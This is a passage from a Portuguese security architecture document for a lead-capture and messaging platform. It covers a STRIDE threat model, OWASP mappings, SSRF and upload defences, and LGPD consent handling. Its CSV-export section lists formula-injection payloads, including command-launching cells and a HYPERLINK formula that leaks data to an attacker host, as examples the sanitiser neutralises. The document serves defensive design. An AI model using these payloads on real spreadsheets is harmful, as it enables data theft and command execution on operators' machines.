- **Cenário S1 — Falsificação de Webhook NixPay:** Um atacante envia um `POST` forjado simulando pagamento aprovado para liberar acesso gratuito na `UserDashboard`.
  - *Mitigação:* Verificação obrigatória de assinatura HMAC sobre o `rawBody` com `crypto.timingSafeEqual`, validação de janela temporal anti-replay e verificação de estado no banco.
- **Cenário S2 — Sequestro ou Forja de Sessão Administrativa:** Tentativa de adivinhar ou forjar token administrativo para assumir o `AdminPanel` e disparar campanhas de phishing para toda a base de leads.
  - *Mitigação:* Tokens assinados com HMAC-SHA-256 de 256 bits de entropia, comparação em tempo constante, expiração curta, revogação por `jti`, rate limiting agressivo no login e proteção client-side via `secureStorage.ts`.
- **Cenário S3 — Abuso de Webhook de Captação (`/api/webhooks/capture/:sourceId`):** Atacante injeta leads falsos ou maliciosos simulando uma fonte de tráfego legítima.
  - *Mitigação:* Autenticação individual por `sourceId` com segredo cifrado em repouso, validação estrita `zod` v4 e rate limiting por origem.

#### T — Tampering (Adulteração de Dados)
- **Cenário T1 — Adulteração de Credenciais ou Snapshots em Repouso:** Modificação indevida de registros no arquivo SQLite ou de arquivos de snapshot de sessão do `playwright-core`.
  - *Mitigação:* Criptografia autenticada **AES-256-GCM** (`authTag` de 128 bits). Qualquer bit alterado invalida a decifragem e dispara alerta de integridade.
- **Cenário T2 — SQL Injection em Buscas, Filtros ou Importação de Leads:** Injeção de cláusulas SQL maliciosas via formulário da Landing Page, webhook de captação ou filtros do `AdminPanel`.
  - *Mitigação:* Uso exclusivo de **prepared statements parametrizados** no `node:sqlite`, somado à validação prévia de tipos e formatos com `zod` v4.
- **Cenário T3 — CSV Formula Injection na Exportação de Leads:** Um atacante cadastra um lead com nome `=CMD|' /C calc'!A0` ou `@SUM(...)` esperando execução de comando quando o operador abrir o CSV exportado no Excel/LibreOffice.
  - *Mitigação:* Sanitizador dedicado de exportação CSV que neutraliza qualquer célula iniciada por `=`, `+`, `-`, `@`, `\t` ou `\r`.
- **Cenário T4 — Adulteração de Estado no Navegador:** Manipulação manual do `localStorage` ou de parâmetros de requisição no checkout/dashboard.
  - *Mitigação:* `secureStorage.ts` descarta payloads corrompidos; toda regra de preço, status de pagamento e permissão é recalculada autoritativamente no servidor.

#### R — Repudiation (Repúdio de Ações)
- **Cenário R1 — Disparo Indevido ou Alteração de Configuração sem Rastro:** Operador altera credenciais, importa base ou dispara campanha e nega posteriormente a autoria.
  - *Mitigação:* Trilha de auditoria persistente na `HistoryTab` registrando timestamp UTC, identificador do ator (`sub`/`jti`), ação executada, recurso afetado e resultado, complementada por alertas em tempo real no canal administrativo do Telegram.
- **Cenário R2 — Contestação de Consentimento LGPD (Opt-in / Opt-out):** Titular questiona quando autorizou o contato ou afirma ter solicitado descadastramento antes de um disparo.
  - *Mitigação:* Registro imutável de origem e timestamp de **Opt-in**, registro imediato de **Opt-out** no histórico do lead e verificação atômica obrigatória na Lista de Supressão imediatamente antes de cada envio.

#### I — Information Disclosure (Vazamento de Informações)
- **Cenário I1 — Vazamento de Credenciais via Backup, Logs ou Respostas da API:** Exposição de tokens Telegram, WhatsApp Cloud API, Evolution API ou chaves NixPay em logs de erro ou payloads de leitura do `AdminPanel`.
  - *Mitigação:* Cifragem AES-256-GCM em repouso, mascaramento irreversível em respostas GET da API (apenas últimos caracteres ou indicador de "configurado"), redação automática em logs e isolamento de `server/data/.secrets.json` (`0600`).
- **Cenário I2 — Vazamento Cross-Instance em `playwright-core`:** Sessão ou cookies de uma conta/instância vazando para outra instância de automação.
  - *Mitigação:* Diretórios `user-data` fisicamente segregados (`server/data/instances/<id>/user-data`), snapshots cifrados por instância e limpeza rigorosa de processos órfãos.
- **Cenário I3 — Enumeração de Dados de Outros Clientes (IDOR) ou Exposição de PII:** Cliente acessando pedidos ou dados de terceiros na `UserDashboard`.
  - *Mitigação:* Controle de propriedade por `ownerId` em toda consulta, headers de cache restritivos (`Cache-Control: no-store` em respostas sensíveis) e mensagens de erro genéricas sem stack traces em produção.
- **Cenário I4 — SSRF em Webhooks HTTP de Campanhas:** Operador comprometido ou configuração maliciosa apontando um Webhook HTTP de saída para `http://169.254.169.254/latest/meta-data` ou serviços internos (`127.0.0.1`, rede Docker privada).
  - *Mitigação:* Validação de DNS/IP resolvido bloqueando faixas privadas (RFC 1918), loopback, link-local, multicast e exigindo esquema HTTPS para destinos externos.

#### D — Denial of Service (Negação de Serviço)
- **Cenário D1 — Exaustão por Upload Malicioso ou Lote Gigante (`multer`):** Envio de arquivos gigantes, *zip bombs* ou CSVs malformados para travar o event loop do Node.js ou esgotar o disco.
  - *Mitigação:* Limites rígidos de tamanho e MIME no `multer`, validação de formato em fluxo e processamento paginado/em lotes otimizado para 12.000+ leads sem bloqueio do event loop.
- **Cenário D2 — Flood de Requisições em Endpoints Públicos e Webhooks:** Ataque automatizado contra o funil, checkout ou `/api/webhooks/capture/:sourceId`.
  - *Mitigação:* Rate limiting multicamada por IP, por rota e por `sourceId`.
- **Cenário D3 — Bloqueio de Canais Externos (Banimento/Throttling em WhatsApp/Telegram):** Disparo descontrolado excedendo limites das APIs externas, gerando cascata de erros HTTP 429 e banimento da conta comercial.
  - *Mitigação:* Limites por minuto e diários por canal, backoff exponencial com jitter e **Circuit Breaker** com pausa automática de campanhas em falhas consecutivas.
- **Cenário D4 — Vazamento de Processos Órfãos do Chromium (`playwright-core`):** Instâncias travadas acumulando RAM/CPU até causar OOM Kill no container Docker.
  - *Mitigação:* Ciclo de vida gerenciado com timeouts explícitos, sanitização determinística de processos órfãos/zombies e limites de recursos (`mem_limit`, `pids_limit`) no Docker.

#### E — Elevation of Privilege (Elevação de Privilégio)
- **Cenário E1 — Escalonamento de Cliente (`UserDashboard`) para Administrador (`AdminPanel`):** Manipulação de claims, cookies ou rotas para invocar endpoints administrativos.
  - *Mitigação:* Segregação estrita de middlewares e escopos (`role`), verificação criptográfica HMAC no backend e ausência de confiança em parâmetros de permissão enviados pelo cliente (*mass assignment* bloqueado via `zod` v4).
- **Cenário E2 — Escape de Container ou Acesso ao Host via Processo Node/Chromium:** Exploração de vulnerabilidade no runtime ou no browser automatizado tentando obter privilégios `root` no host.
  - *Mitigação:* Container Docker executado como **usuário não-root**, remoção de Linux capabilities (`cap_drop: ALL`), `no-new-privileges:true`, volume persistente estritamente escopado e superfície mínima de portas.

### 4.3 Matriz Consolidada de Riscos STRIDE

| ID | Categoria | Ameaça / Vetor | Ativo Afetado | Prob. | Impacto | Risco Inerente | Controles Implementados no DragonPlayer | Risco Residual |
| :--- | :--- | :--- | :--- | :---: | :---: | :---: | :--- | :---: |
| **T-01** | Spoofing | Forja de webhook de pagamento NixPay | Receita / Acesso | Alta | Crítico | **Crítico** | HMAC sobre `rawBody`, `timingSafeEqual`, janela anti-replay, idempotência SQLite | **Baixo** |
| **T-02** | Spoofing | Forja ou brute-force de token admin | `AdminPanel` / Base | Média | Crítico | **Crítico** | HMAC-SHA-256 256-bit, `timingSafeEqual`, TTL curto, revogação `jti`, rate limit login | **Baixo** |
| **T-03** | Tampering | SQL Injection em formulários/filtros | `node:sqlite` | Alta | Crítico | **Crítico** | Queries 100% parametrizadas (`node:sqlite`) + `zod` v4 schema-first | **Muito Baixo** |
| **T-04** | Tampering | CSV Formula Injection em exportação | Estação do operador | Média | Alto | **Alto** | Sanitização obrigatória de prefixos `=`, `+`, `-`, `@`, `\t`, `\r` | **Muito Baixo** |
| **T-05** | Tampering | Adulteração de credenciais/snapshots | `.secrets` / SQLite | Baixa | Crítico | **Alto** | AES-256-GCM com `authTag` verificada e IV único CSPRNG | **Muito Baixo** |
| **T-06** | Repudiation | Disparo sem rastreabilidade / LGPD | Conformidade / Marca | Média | Alto | **Alto** | `HistoryTab` auditável, registro de Opt-in/Opt-out, alertas Telegram | **Baixo** |
| **T-07** | Info. Disc. | Vazamento de API keys de canais | Telegram/WA/NixPay | Média | Crítico | **Crítico** | AES-256-GCM, volume isolado `0600`, mascaramento em API, logs higienizados | **Baixo** |
| **T-08** | Info. Disc. | Vazamento cross-instance Playwright | Sessões automatizadas | Média | Alto | **Alto** | `server/data/instances/<id>/user-data` isolado + snapshots cifrados | **Baixo** |
| **T-09** | Info. Disc. | SSRF via Webhook HTTP de campanha | Rede interna / Cloud | Média | Alto | **Alto** | Bloqueio de IPs privados/loopback/link-local + validação HTTPS pós-DNS | **Baixo** |
| **T-10** | DoS | Exaustão por upload ou lote massivo | CPU / RAM / Disco | Alta | Médio | **Alto** | Limites `multer` (tamanho/MIME), parsing seguro em lotes (12.000+ leads) | **Baixo** |
| **T-11** | DoS | Flood e banimento de canais externos | Reputação / Disponib. | Alta | Alto | **Crítico** | Rate limiting por minuto/dia + backoff exponencial + Circuit Breaker | **Baixo** |
| **T-12** | Elev. Priv. | Escape de container / acesso root | Host Docker | Baixa | Crítico | **Alto** | Usuário não-root, `cap_drop: ALL`, `no-new-privileges`, portas mínimas | **Muito Baixo** |

---

## 5. Conformidade OWASP Top 10 (2021/2025) & OWASP ASVS Nível 2

A engenharia de segurança do DragonPlayer adota como linha de base o **OWASP Top 10** (cobrindo as categorias consolidadas de 2021 e a evolução de 2025 voltada a *Supply Chain*, *API Security* e *Exceptional Conditions*) e os requisitos verificáveis do **OWASP ASVS (Application Security Verification Standard) Nível 2** — o padrão recomendado para aplicações que processam transações financeiras, dados pessoais (PII) e integrações B2B/omnichannel.

### 5.1 Mapeamento Ponto a Ponto — OWASP Top 10

| Código OWASP | Categoria de Vulnerabilidade | Exposição Potencial no DragonPlayer | Controles Defensivos Implementados |
| :--- | :--- | :--- | :--- |
| **A01** | **Broken Access Control** | Acesso de visitante ao `AdminPanel`, cliente vendo pedido de terceiro (`IDOR`), webhook de captação acessando rotas administrativas | `authMiddleware.ts` com isolamento por zona de confiança, verificação HMAC em tempo constante, validação de `ownerId` na `UserDashboard`, deny-by-default em rotas protegidas e CORS restrito por allowlist |
| **A02** | **Cryptographic Failures** | Credenciais Telegram/WhatsApp/NixPay ou snapshots Playwright em texto claro; uso de IV repetido ou comparação insegura | `server/security/crypto.ts` com **AES-256-GCM** (IV único de 12 bytes CSPRNG + `authTag` 16 bytes), HMAC-SHA-256 + `timingSafeEqual`, chave mestra isolada em `server/data/.secrets.json` (`0600`), TLS 1.2+/1.3 obrigatório e `e2ee.ts`/`secureStorage.ts` no cliente |
| **A03** | **Injection (SQLi, XSS, CSV Formula)** | Injeção SQL no `node:sqlite`, XSS em formulários/renderização de leads, CSV Formula Injection em planilhas exportadas | Queries 100% parametrizadas no `node:sqlite`, validação schema-first com `zod` v4, CSP rigorosa via `helmet` v9, escape contextual no React e sanitização de prefixos `=`, `+`, `-`, `@`, `\t`, `\r` na exportação CSV |
| **A04** | **Insecure Design** | Liberação de acesso sem reconciliação transacional, spam sem controle de Opt-out, disparo sem freio de falhas | Arquitetura *Security by Design*: idempotência transacional NixPay, verificação atômica de Lista de Supressão (Opt-out), Circuit Breaker por canal e isolamento de diretórios `user-data` do `playwright-core` |
| **A05** | **Security Misconfiguration** | Headers HTTP permissivos, CORS `*` com credenciais, vazamento de stack traces, container rodando como `root` | `helmet` v9 endurecido (CSP, HSTS, X-Frame-Options, nosniff), CORS estrito por origem, tratamento centralizado de erros sem stack trace em produção, Docker não-root e volume `server/data` fora da raiz estática |
| **A06** | **Vulnerable & Outdated Components** | Dependências com CVEs conhecidos no ecossistema npm ou binários obsoletos do Chromium | Stack moderna (`helmet` v9, `zod` v4, módulo nativo `node:sqlite` e `node:crypto` reduzindo superfície de pacotes terceiros), lockfile travado, auditoria periódica (`npm audit`) e imagens base mínimas |
| **A07** | **Identification & Authentication Failures** | Brute-force no painel admin, sessões eternas sem revogação, vazamento de tokens em storage inseguro | Rate limit restrito em login, tokens HMAC com expiração curta (`exp`) e `jti` revogável, invalidação no logout, `secureStorage.ts` com TTL e limpeza automática em `401` |
| **A08** | **Software & Data Integrity Failures** | Webhooks forjados sem assinatura, snapshots de sessão adulterados em disco, uploads malformados | Assinatura HMAC obrigatória em webhooks NixPay sobre `rawBody`, AES-256-GCM autenticado (`authTag`) para segredos e snapshots, validação rigorosa de uploads no `multer` e lockfile determinístico |
| **A09** | **Security Logging & Monitoring Failures** | Ataques silenciosos em webhooks, falhas de decifragem ou abuso de disparo sem visibilidade | Trilha de auditoria persistente (`HistoryTab`), alertas críticos em tempo real via Telegram, correlação de falhas consecutivas no Circuit Breaker e higienização estrita de logs (zero vazamento de tokens/PII) |
| **A10** | **Server-Side Request Forgery (SSRF)** | Webhooks HTTP de campanhas redirecionados para `localhost`, serviços internos Docker ou metadata cloud (`169.254.169.254`) | Validador de destino de Webhook HTTP com resolução DNS prévia, bloqueio estrito de faixas RFC 1918/loopback/link-local/IPv6 interno, exigência de HTTPS e desativação de redirecionamentos arbitrários |

### 5.2 Hardening de Cabeçalhos HTTP (`helmet` v9) & Política de CORS

A borda da aplicação Express utiliza **`helmet` v9** configurado explicitamente para minimizar ataques baseados em navegador (XSS refletido/armazenado, Clickjacking, MIME-Sniffing, downgrade de protocolo e vazamento de Referrer):

| Cabeçalho / Diretiva | Configuração Defensiva no DragonPlayer | Proteção Provida |
| :--- | :--- | :--- |
| **`Content-Security-Policy` (CSP)** | `default-src 'self'`; `script-src 'self'`; `object-src 'none'`; `base-uri 'self'`; `frame-ancestors 'none'`; `connect-src 'self' https:` (origens estritas) | Bloqueia execução de scripts inline não autorizados, plugins legados e exfiltração de dados para domínios desconhecidos. |
| **`Strict-Transport-Security` (HSTS)** | `max-age=31536000; includeSubDomains; preload` (em produção HTTPS) | Impede ataques de downgrade SSL/TLS (*SSL Stripping*) obrigando o navegador a usar exclusivamente HTTPS. |
| **`X-Frame-Options`** | `DENY` (alinhado com CSP `frame-ancestors 'none'`) | Mitiga ataques de **Clickjacking** impedindo que o `AdminPanel`, Checkout ou `UserDashboard` sejam embutidos em `<iframe>` malicioso. |
| **`X-Content-Type-Options`** | `nosniff` | Impede que navegadores interpretem arquivos enviados (ex.: CSV/imagens) como scripts executáveis via *MIME sniffing*. |
| **`Referrer-Policy`** | `strict-origin-when-cross-origin` (ou `no-referrer` em rotas sensíveis) | Evita vazamento de identificadores de URL, tokens de query ou caminhos internos para sites externos. |
| **`Cross-Origin-Opener-Policy` / `Resource-Policy`** | `same-origin` | Isola o contexto de navegação contra ataques cross-origin (Spectre / XS-Leaks). |
| **`X-Powered-By`** | Removido (`app.disable('x-powered-by')`) | Elimina fingerprinting trivial da stack Express em respostas HTTP. |

#### Política de CORS Restrito
- **Zero Wildcard em Rotas Autenticadas:** O uso de `Access-Control-Allow-Origin: *` combinado com credenciais é estritamente proibido.
- **Allowlist Explícita por Ambiente:** Apenas as origens oficiais configuradas para o frontend do DragonPlayer (Landing Page, `UserDashboard` e `AdminPanel`) são autorizadas no cabeçalho `Origin`.
- **Métodos e Cabeçalhos Mínimos:** Restringe `Access-Control-Allow-Methods` aos verbos efetivamente usados (`GET, POST, PUT, PATCH, DELETE, OPTIONS`) e limita `Access-Control-Allow-Headers` aos cabeçalhos esperados (`Content-Type`, `Authorization`, assinaturas de webhook).

### 5.3 Validação Estrita com `zod` v4 & Imunidade a SQL Injection (`node:sqlite`)

#### Validação Schema-First (`zod` v4)
Toda fronteira de entrada da aplicação — corpo JSON de requisições HTTP, parâmetros de rota (`:sourceId`, `:id`), query strings de paginação/filtro, payloads de webhooks e linhas de arquivos importados — passa por validação estrita com **`zod` v4** antes de alcançar qualquer regra de negócio ou camada de persistência:

- **Rejeição / Strip de Campos Desconhecidos:** Elimina ataques de **Mass Assignment** (ex.: um usuário enviando `"role": "admin"` ou `"status": "paid"` no corpo de criação de lead/checkout).
- **Limites de Comprimento e Formato:** Strings possuem limites máximos explícitos (`max`), e-mails e telefones são validados e normalizados em formato canônico (E.164), URLs de webhook exigem protocolo válido e números de paginação possuem teto máximo (prevenindo queries sem limite / DoS).
- **Erros Sanitizados:** Em caso de falha de validação, a API retorna `400 Bad Request` com mensagens estruturadas de campo sem expor estrutura interna de tabelas ou exceções do SQLite.

#### Queries 100% Parametrizadas no `node:sqlite`
O DragonPlayer utiliza o driver nativo **`node:sqlite`** do Node.js com **Prepared Statements parametrizados** (`?` ou parâmetros nomeados `$param`) em 100% das operações de leitura, inserção, atualização e exclusão:

- **Separação Estrita entre Comando e Dado:** O motor SQLite compila a árvore sintática da query independentemente dos valores vinculados, tornando **SQL Injection estruturalmente impossível**, mesmo quando leads contêm aspas, pontos-e-vírgulas ou operadores SQL literais.
- **Ordenação e Filtros Dinâmicos via Allowlist:** Quando o `AdminPanel` permite ordenar ou filtrar listagens de leads/campanhas, os nomes de colunas e direções (`ASC`/`DESC`) jamais são interpolados diretamente — são mapeados através de um dicionário estático fechado (*strict allowlist*).
- **Transações Atômicas (`BEGIN IMMEDIATE` / `COMMIT` / `ROLLBACK`):** Aplicadas em reconciliação de pagamentos NixPay, importação em lote de 12.000+ leads e registro de Opt-out, garantindo integridade referencial e ausência de estados parciais.

### 5.4 Defesa Contra XSS, CSRF e SSRF

#### 1. Proteção contra XSS (Cross-Site Scripting)
- **Escape Automático na Camada React:** Toda exibição de nome de lead, mensagem de histórico ou metadado de campanha é renderizada como texto seguro (sem uso de `dangerouslySetInnerHTML` para conteúdo não confiável).
- **Sanitização na Entrada + CSP na Saída:** Combina validação `zod` v4, CSP via `helmet` v9 e bloqueio de esquemas perigosos (`javascript:`, `data:text/html`) em links configuráveis de campanhas e funis.

#### 2. Proteção contra CSRF (Cross-Site Request Forgery)
- **Autenticação via Header `Authorization`:** O painel administrativo transmite o token HMAC no cabeçalho explícito `Authorization: Bearer <token>` (não em cookies enviados automaticamente pelo navegador em requisições cross-site), eliminando o vetor clássico de CSRF.
- **Política `SameSite` + Validação de Origem:** Para qualquer contexto que utilize cookies ou endpoints públicos com efeitos colaterais, aplica-se `SameSite=Strict/Lax`, verificação de `Origin`/`Referer` contra a allowlist e proteção de CORS.

#### 3. Proteção contra SSRF (Server-Side Request Forgery) em Webhooks HTTP
Como o DragonPlayer permite que administradores configurem **Webhooks HTTP de saída** para integrar eventos de funil e campanhas a CRMs ou plataformas externas, um endereço malicioso poderia tentar alcançar serviços internos do servidor ou metadados de nuvem. O validador anti-SSRF aplica as seguintes barreiras antes de abrir a conexão:

1. **Validação de Esquema e Porta:** Permite estritamente `https://` em produção (bloqueando `file://`, `gopher://`, `ftp://`, `http://` não autorizado) e restringe portas não padronizadas.
2. **Resolução DNS Prévia e Inspeção do IP Real:** Resolve o hostname via DNS e valida **todos** os endereços IPv4/IPv6 retornados contra uma lista de bloqueio (*denylist* de redes internas):
   - Loopback (`127.0.0.0/8`, `::1`)
   - Redes privadas RFC 1918 (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`)
   - Link-Local & Cloud Metadata (`169.254.0.0/16`, `fe80::/10`)
   - Carrier-Grade NAT (`100.64.0.0/10`) e Multicast/Broadcast (`224.0.0.0/4`, `0.0.0.0/8`)
3. **Prevenção contra DNS Rebinding & Redirect Bypass:** Desabilita redirecionamentos HTTP automáticos (`redirect: 'error'` ou revalidação completa do IP a cada hop), impõe timeout estrito de conexão/leitura e limita o tamanho máximo da resposta lida do servidor remoto.

### 5.5 Matriz de Conformidade OWASP ASVS Nível 2

| Capítulo ASVS | Domínio de Verificação | Status no DragonPlayer | Evidência Arquitetural |
| :--- | :--- | :---: | :--- |
| **V1** | Arquitetura, Design e Modelagem de Ameaças | **Aderente** | Modelagem STRIDE completa, Trust Boundaries documentadas e separação estrita de zonas |
| **V2** | Autenticação | **Aderente** | Tokens HMAC-SHA-256, `timingSafeEqual`, TTL curto, revogação `jti`, rate limit em login |
| **V3** | Gerenciamento de Sessão | **Aderente** | Expiração server-side, revogação no logout, `secureStorage.ts` com limpeza em `401` |
| **V4** | Controle de Acesso | **Aderente** | `authMiddleware.ts` fail-closed, isolamento Público / `UserDashboard` / `AdminPanel`, anti-IDOR |
| **V5** | Validação, Sanitização e Codificação | **Aderente** | `zod` v4 schema-first, prepared statements `node:sqlite`, sanitização CSV Formula Injection |
| **V6** | Criptografia em Repouso | **Aderente** | `server/security/crypto.ts` (AES-256-GCM AEAD), CSPRNG 12B IV, `.secrets.json` `0600` |
| **V7** | Tratamento de Erros e Logging | **Aderente** | `HistoryTab` + alertas Telegram, redação de segredos em logs, respostas de erro genéricas |
| **V8** | Proteção de Dados | **Aderente** | Mascaramento de credenciais em APIs GET, minimização LGPD, `Cache-Control: no-store` |
| **V9** | Comunicação | **Aderente** | HTTPS/TLS 1.2+ obrigatório, HSTS via `helmet` v9, verificação de certificados em chamadas externas |
| **V10** | Código Malicioso & Integridade | **Aderente** | Lockfile determinístico, verificação `authTag` em snapshots Playwright, sem `eval()` dinâmico |
| **V11** | Lógica de Negócio | **Aderente** | Idempotência NixPay, máquina de estados de pagamento, Opt-out atômico, Circuit Breaker |
| **V12** | Arquivos e Recursos (`multer`) | **Aderente** | Limites de tamanho/MIME, validação de estrutura CSV, processamento em lotes (12.000+ leads) |
| **V13** | API e Web Services | **Aderente** | Assinatura HMAC em webhooks, anti-replay, CORS restrito, proteção SSRF, Rate Limiting |
| **V14** | Configuração & Infraestrutura | **Aderente** | `helmet` v9, Docker não-root, `cap_drop: ALL`, volume `server/data` isolado fora do webroot |

---

## 6. Segurança em Importação/Exportação de Dados, Privacidade & LGPD

Como plataforma de captação de leads e automação de campanhas em escala, o DragonPlayer lida diariamente com **importação de listas massivas (12.000+ leads)**, **exportação de relatórios operacionais em CSV** e **comunicação ativa multicanal**. Essa operação concentra dois riscos críticos de mundo real: **vetores de ataque em arquivos de dados** (CSV Formula Injection e DoS por upload) e **passivos regulatórios de privacidade e anti-spam (LGPD — Lei nº 13.709/2018)**.

### 6.1 Proteção contra CSV Formula Injection (Excel / DDE Injection)

Quando leads captados publicamente pela Landing Page ou por webhooks externos são posteriormente exportados em formato `.csv` pelo `AdminPanel` e abertos em planilhas (Microsoft Excel, LibreOffice Calc, Google Sheets), um atacante pode cadastrar um nome ou observação maliciosa iniciada por caracteres de fórmula:

```text
Exemplos de Payloads Maliciosos Neutralizados na Exportação CSV:
- =CMD|' /C powershell ...'!A0
- +HYPERLINK("https://attacker.invalid/leak?d="&A2, "Clique aqui")
- -2+3+cmd|' /C calc'!A0
- @SUM(1+1)*cmd|' /C calc'!A0
- \t=1+1   (tentativa de bypass usando tabulação ou retorno de carro inicial)
```

#### Mecanismo de Sanitização na Exportação

Antes da serialização de **qualquer campo textual** em arquivos CSV exportados pelo DragonPlayer, o pipeline de exportação aplica higienização determinística:

1. **Detecção de Prefixos Perigosos:** Verifica se o valor (incluindo após eventuais espaços de controle ou quebras de linha) começa com qualquer um dos caracteres gatilho: `=`, `+`, `-`, `@`, `\t` (tabulação) ou `\r` (carriage return).
2. **Neutralização Segura (Escaping de Fórmula):** Prefixa o conteúdo com apóstrofo simples (`'`) — forçando qualquer software de planilha a interpretar a célula estritamente como **string literal**, jamais como expressão executável — e aplica *RFC 4180 CSV quoting* adequado (duplicação de aspas internas `""` e envolvimento em aspas duplas).
3. **Preservação de Integridade para Dados Legítimos:** Telefones iniciados com `+` (ex.: `+55...`) recebem tratamento seguro para não disparar interpretação aritmética/fórmula em planilhas, preservando o número legível para análise operacional.
4. **Cabeçalhos HTTP Seguros no Download:** Respostas de exportação enviam `Content-Type: text/csv; charset=utf-8`, `Content-Disposition: attachment; filename="..."` e `X-Content-Type-Options: nosniff`.

### 6.2 Segurança no Pipeline de Upload (`multer`) para Lotes de 12.000+ Leads

A funcionalidade de importação em massa de leads é um alvo clássico de ataques de exaustão de memória (*Out-of-Memory DoS*), *path traversal* via nome de arquivo e injeção de arquivos maliciosos. O pipeline baseado em **`multer`** implementa defesas em camada:

| Camada de Defesa | Controle Implementado no Pipeline de Upload | Risco Mitigado |
| :--- | :--- | :--- |
| **Limitação de Tamanho** | Limite rígido de bytes por arquivo (`limits.fileSize`) e máximo de 1 arquivo por requisição (`limits.files: 1`) | Exaustão de disco e memória RAM por uploads gigantes. |
| **Validação de MIME e Extensão** | Allowlist estrita (`text/csv`, `application/vnd.ms-excel`, `text/plain` conforme parser) + inspeção de conteúdo real (rejeição de binários/executáveis disfarçados) | Upload de scripts, binários ou arquivos corrompidos (*polyglot files*). |
| **Descarte do Nome Original** | O `originalname` fornecido pelo cliente nunca é usado para compor caminhos no sistema de arquivos (prevenção total de **Path Traversal** `../../`) | Sobrescrita arbitrária de arquivos no servidor ou em `server/data/`. |
| **Armazenamento Efêmero & Cleanup** | Processamento controlado com descarte imediato do buffer/arquivo temporário em bloco `finally` após o término ou falha | Acúmulo de PII residual em disco temporário (`/tmp`). |
| **Parsing em Lotes (Chunking)** | Processamento transacional em lotes otimizados para **12.000+ leads** com validação `zod` v4 linha a linha, deduplicação e contadores de linhas rejeitadas | Travamento do Event Loop do Node.js e inserção parcial/corrompida no `node:sqlite`. |
| **Proteção contra ReDoS** | Expressões regulares lineares e simples na normalização de telefone/e-mail, evitando backtracking catastrófico em entradas maliciosas | CPU 100% por strings especialmente criadas no CSV. |

### 6.3 Conformidade LGPD (Lei nº 13.709/2018) & Governança Anti-Spam

O DragonPlayer incorpora **Privacy by Design** diretamente no modelo de dados e no motor de disparo omnichannel, assegurando aderência aos princípios da LGPD (finalidade, adequação, necessidade, transparência, segurança e prestação de contas) e às políticas anti-spam dos provedores (Meta/WhatsApp e Telegram):

#### 1. Gestão Obrigatória de Opt-in (Base Legal de Consentimento)
- Todo lead captado registra explicitamente seu **status de consentimento (`opt_in`)**, acompanhado de **origem da captação** (`sourceId`, formulário ou importação auditada) e **timestamp UTC** de registro.
- Leads sem base válida ou marcados como inaptos não são elegíveis para disparos promocionais.

#### 2. Lista de Supressão (Opt-out) Verificada Atomicamente Antes de Cada Disparo
- O sistema mantém uma **Lista de Supressão (Opt-out / Do-Not-Contact)** indexada por identificadores normalizados (telefone E.164, e-mail, chat ID).
- **Verificação Atômica Pré-Disparo (*Just-in-Time Guard*):** Mesmo que uma campanha tenha sido agendada ou enfileirada horas antes com milhares de destinatários, o motor de envio consulta a Lista de Supressão **imediatamente antes da transmissão individual de cada mensagem**. Se o titular solicitou descadastramento no intervalo entre o agendamento e o envio, o disparo é abortado instantaneamente e marcado como `SUPPRESSED_OPT_OUT`.
- **Proteção contra Reimportação Acidental:** Ao importar um novo lote de 12.000+ leads via CSV, contatos previamente presentes na Lista de Supressão **nunca** têm seu estado de Opt-out sobrescrito para ativo.

#### 3. Descadastramento Imediato & Histórico do Lead
- Quando um titular aciona o descadastramento (por link de Opt-out, palavra-chave de resposta ou solicitação operacional), o estado é atualizado imediatamente em transação atômica no `node:sqlite` e gravado no **histórico auditável do lead** (`HistoryTab` + registro individual), garantindo prova inequívoca de atendimento imediato.

#### 4. Minimização de Dados & Direitos do Titular (Art. 18 da LGPD)
- **Minimização:** Coleta estritamente os campos necessários ao funil comercial e entrega do serviço, evitando armazenamento supérfluo de dados sensíveis (Art. 5º, II).
- **Atendimento aos Direitos do Titular:** A arquitetura suporta localização rápida por identificador normalizado para **confirmação de tratamento**, **acesso**, **correção de dados incompletos**, **revogação do consentimento (Opt-out)** e **eliminação/anonimização** preservando apenas o hash mínimo na Lista de Supressão para impedir recontato futuro indevido.

### 6.4 Fluxo Atômico de Verificação LGPD (Opt-in / Opt-out) no Motor Omnichannel

```mermaid
flowchart TD
    START["Início do Disparo Individual\n(Worker de Campanha)"] --> NORM["1. Normaliza Identificador\n(Telefone E.164 / E-mail / ChatID)"]
    NORM --> SUPP{"2. Consulta Atômica na\nLista de Supressão (Opt-out)"}
    SUPP -- "Presente na Supressão" --> BLOCK1["BLOQUEIA DISPARO\nStatus: SUPPRESSED_OPT_OUT"]
    BLOCK1 --> LOG1["Registra na Trilha de Auditoria\n(Sem envio ao canal externo)"]

    SUPP -- "Não Suprimido" --> OPTIN{"3. Verifica Opt-in Válido\ne Status do Lead"}
    OPTIN -- "Sem Consentimento" --> BLOCK2["BLOQUEIA DISPARO\nStatus: SKIPPED_NO_OPTIN"]
    BLOCK2 --> LOG1

    OPTIN -- "Opt-in Confirmado" --> RL{"4. Verifica Rate Limit\ne Circuit Breaker do Canal"}
    RL -- "Limite / Circuito Aberto" --> PAUSE["Adia com Backoff Exponencial\nou Pausa Campanha"]
    RL -- "Permitido" --> SEND["5. Decifra Credencial em Memória\n(AES-256-GCM) e Envia Mensagem"]
    SEND --> LOG2["6. Persiste Resultado e Timestamp\nno Histórico do Lead + HistoryTab"]
```

---

## 7. Isolamento de Instâncias `playwright-core` & Hardening de Infraestrutura Docker

Além das integrações oficiais via API REST (WhatsApp Business Cloud API, Evolution API, Telegram Bot API e NixPay), o DragonPlayer orquestra **instâncias persistentes de navegador headless com `playwright-core`** para fluxos avançados de automação web. Navegadores automatizados ampliam significativamente a superfície de ataque (consumo elevado de memória, processos filhos Chromium, cookies persistentes, IndexedDB, LocalStorage e risco de vazamento entre sessões). Por isso, a arquitetura impõe **isolamento estrito por instância**, **cifragem de snapshots em repouso** e **hardening defensivo no container Docker**.

### 7.1 Segregação de Perfis (`server/data/instances/<id>/user-data`)

Cada instância gerenciada pelo DragonPlayer recebe um identificador único (UUID v4 não sequencial) e um diretório físico exclusivo no volume persistente isolado:

```text
Hierarquia Isolada de Volumes Persistentes (Fora de Qualquer Diretório Público):
server/data/
├── .secrets.json                       # Permissões 0600 — Chaves mestras AES-256 e HMAC
├── dragonplayer.sqlite                 # Permissões 0600 — Banco de dados principal (node:sqlite)
└── instances/
    ├── <instance-uuid-1>/
    │   ├── user-data/                  # Perfil Chromium isolado (Cookies, IndexedDB, Cache)
    │   └── session.snapshot.enc        # Snapshot de sessão cifrado em AES-256-GCM
    └── <instance-uuid-N>/
        ├── user-data/                  # Sem compartilhamento de estado com <instance-uuid-1>
